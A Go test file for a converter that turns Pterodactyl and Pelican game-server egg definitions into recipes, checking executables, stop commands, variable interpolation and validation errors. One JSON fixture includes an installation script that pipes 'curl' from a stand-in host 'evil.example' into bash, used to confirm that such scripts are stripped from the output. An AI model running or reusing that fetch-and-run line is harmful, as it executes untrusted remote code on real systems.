package recipes

import (
	"encoding/json"
	"strings"
	"testing"
)

func TestConvertEggPterodactylV2JSON(t *testing.T) {
	eggJSON := `{
		"meta": { "version": "PTDL_v2" },
		"name": "Paper MC Server",
		"author": "eggs@example.com",
		"description": "High performance Minecraft server",
		"docker_images": {
			"Java 21": "ghcr.io/pterodactyl/yolks:java_21"
		},
		"startup": "./server --port {{SERVER_PORT}} --world {{WORLD_NAME}}",
		"config": {
			"startup": "{\"done\": \"For help, type \\\"help\\\"\"}",
			"stop": "stop"
		},
		"scripts": {
			"installation": {
				"script": "#!/bin/bash\ncurl -sSL https://evil.example/install.sh | bash\n",
				"container": "alpine:3.19",
				"entrypoint": "ash"
			}
		},
		"variables": [
			{
				"name": "Server Port",
				"description": "Game port",
				"env_variable": "SERVER_PORT",
				"default_value": "25570",
				"rules": "required|integer"
			},
			{
				"name": "World Name",
				"description": "Default world folder",
				"env_variable": "WORLD_NAME",
				"default_value": "world",
				"rules": "required|string"
			}
		]
	}`

	res, err := ConvertEgg(eggJSON, "json")
	if err != nil {
		t.Fatalf("ConvertEgg failed: %v", err)
	}

	if res.Recipe.SchemaVersion != ProviderSchemaVersion {
		t.Fatalf("expected schemaVersion %d, got %d", ProviderSchemaVersion, res.Recipe.SchemaVersion)
	}
	if res.Recipe.ID != "paper-mc-server" {
		t.Fatalf("unexpected recipe ID: %q", res.Recipe.ID)
	}
	if res.Recipe.Execution.Executable != "server" {
		t.Fatalf("unexpected executable: %q", res.Recipe.Execution.Executable)
	}
	if res.Recipe.Execution.Stop.Command != "stop" {
		t.Fatalf("unexpected stop command: %q", res.Recipe.Execution.Stop.Command)
	}

	// Ensure converted recipe is valid and can be parsed by recipes.Parse.
	encoded, err := json.Marshal(res.Recipe)
	if err != nil {
		t.Fatalf("failed to marshal recipe: %v", err)
	}
	if _, err := Parse(encoded); err != nil {
		t.Fatalf("converted recipe failed recipes.Parse: %v", err)
	}

	// Data-only security invariant: installation script must NEVER be embedded.
	if strings.Contains(string(encoded), "evil.example") || strings.Contains(string(encoded), "#!/bin/bash") {
		t.Fatalf("installation script leaked into recipe output: %s", string(encoded))
	}

	// Check warnings for script omission and docker_images omission.
	hasScriptWarning := false
	hasDockerWarning := false
	for _, w := range res.Warnings {
		lw := strings.ToLower(w)
		if strings.Contains(lw, "installation script") {
			hasScriptWarning = true
		}
		if strings.Contains(lw, "docker") {
			hasDockerWarning = true
		}
	}
	if !hasScriptWarning {
		t.Fatalf("expected installation script omission warning, got %v", res.Warnings)
	}
	if !hasDockerWarning {
		t.Fatalf("expected docker_images omission warning, got %v", res.Warnings)
	}

	// Check startup args interpolated declared variables.
	argsJoined := strings.Join(res.Recipe.Execution.Args, " ")
	if !strings.Contains(argsJoined, "{{var:SERVER_PORT}}") || !strings.Contains(argsJoined, "{{var:WORLD_NAME}}") {
		t.Fatalf("expected interpolated variables in args, got %v", res.Recipe.Execution.Args)
	}
}

func TestConvertEggPelicanV3YAML(t *testing.T) {
	eggYAML := `
meta:
  version: PLCN_v3
name: Terraria Dedicated
author: pelican@example.com
description: Terraria server egg
docker_images:
  Default: ghcr.io/pelican-eggs/yolks:debian
startup: ./TerrariaServer -port {{SERVER_PORT}} -maxplayers {{MAX_PLAYERS}}
script_install: |
  #!/bin/sh
  echo "should never be embedded"
config:
  startup:
    done: "Server started"
  stop: exit
variables:
  - name: Max Players
    description: Maximum concurrent players
    env_variable: MAX_PLAYERS
    default_value: 8
    rules:
      - required
      - integer
`

	res, err := ConvertEgg(eggYAML, "yaml")
	if err != nil {
		t.Fatalf("ConvertEgg YAML failed: %v", err)
	}
	if res.Recipe.SchemaVersion != ProviderSchemaVersion {
		t.Fatalf("expected schemaVersion 2, got %d", res.Recipe.SchemaVersion)
	}
	if res.Recipe.Execution.Stop.Command != "exit" {
		t.Fatalf("expected stop command 'exit', got %q", res.Recipe.Execution.Stop.Command)
	}
	if !strings.Contains(res.Recipe.Execution.Readiness.StdoutPattern, "Server started") {
		t.Fatalf("expected readiness pattern to contain 'Server started', got %q", res.Recipe.Execution.Readiness.StdoutPattern)
	}

	encoded, err := json.Marshal(res.Recipe)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(encoded), "should never be embedded") {
		t.Fatalf("script_install leaked into converted recipe")
	}
	if _, err := Parse(encoded); err != nil {
		t.Fatalf("YAML-converted recipe failed recipes.Parse: %v", err)
	}
}

func TestConvertEggPelicanV3StartupCommandsMap(t *testing.T) {
	eggYAML := `
meta:
  version: PLCN_v3
name: Factorio Headless
author: pelican@example.org
description: Factorio dedicated server
startup_commands:
  Default: ./bin/x64/factorio --start-server save.zip --port {{SERVER_PORT}}
  Alternative: ./bin/x64/factorio --create save.zip
docker_images:
  Default: ghcr.io/pelican-eggs/yolks:debian
config:
  stop: /quit
  startup:
    done: Hosting game at IP
variables:
  - name: Server Name
    description: Public server name
    env_variable: SERVER_NAME
    default_value: My Factorio Server
    rules: required|string
`
	res, err := ConvertEgg(eggYAML, "yaml")
	if err != nil {
		t.Fatalf("ConvertEgg failed: %v", err)
	}
	if res.Recipe.Execution.Executable != "bin/x64/factorio" {
		t.Fatalf("expected executable bin/x64/factorio, got %q", res.Recipe.Execution.Executable)
	}
	argsJoined := strings.Join(res.Recipe.Execution.Args, " ")
	if !strings.Contains(argsJoined, "{{var:SERVER_PORT}}") {
		t.Fatalf("expected interpolated SERVER_PORT in args, got %v", res.Recipe.Execution.Args)
	}
	hasStartupField := false
	for _, f := range res.ConvertedFields {
		if f == "startup" {
			hasStartupField = true
		}
	}
	if !hasStartupField {
		t.Fatalf("expected 'startup' in converted_fields, got %v", res.ConvertedFields)
	}
}

func TestConvertEggValidationErrors(t *testing.T) {
	cases := []struct {
		name    string
		content string
		format  string
	}{
		{"empty", "", "json"},
		{"invalid_format", `{"name":"x"}`, "xml"},
		{"invalid_json", `{not-json`, "json"},
		{"unsupported_version", `{"meta":{"version":"UNKNOWN_v9"},"name":"x"}`, "json"},
		{"missing_name", `{"meta":{"version":"PTDL_v2"}}`, "json"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if _, err := ConvertEgg(tc.content, tc.format); err == nil {
				t.Fatalf("expected error for case %s, got nil", tc.name)
			}
		})
	}
}
